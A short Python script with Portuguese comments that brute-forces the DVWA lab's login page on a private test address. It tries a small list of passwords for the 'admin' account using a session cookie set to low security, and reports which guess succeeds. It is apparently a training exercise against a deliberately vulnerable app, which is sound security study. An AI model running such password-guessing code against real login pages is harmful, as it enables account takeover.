
import requests
from urllib.parse import urljoin

BASE_URL = "http://192.168.56.101"
TARGET = urljoin(BASE_URL, "/dvwa/vulnerabilities/brute/")

# Substitua pelo PHPSESSID da sua sessão autenticada.
PHPSESSID = "PHP_SESSION_ID_HERE"

session = requests.Session()

session.cookies.update({
    "PHPSESSID": PHPSESSID,
    "security": "low"
})

passwords = [
    "senha_errada",
    "teste123",
    "password"
]

for password in passwords:
    params = {
        "username": "admin",
        "password": password,
        "Login": "Login"
    }

    response = session.get(TARGET, params=params, timeout=5)

    if "Welcome to the password protected area" in response.text:
        print(f"[SUCCESS] admin:{password}")
    else:
        print(f"[FAILED] admin:{password}")

    # Pequeno intervalo entre requisições.
    import time
    time.sleep(1)
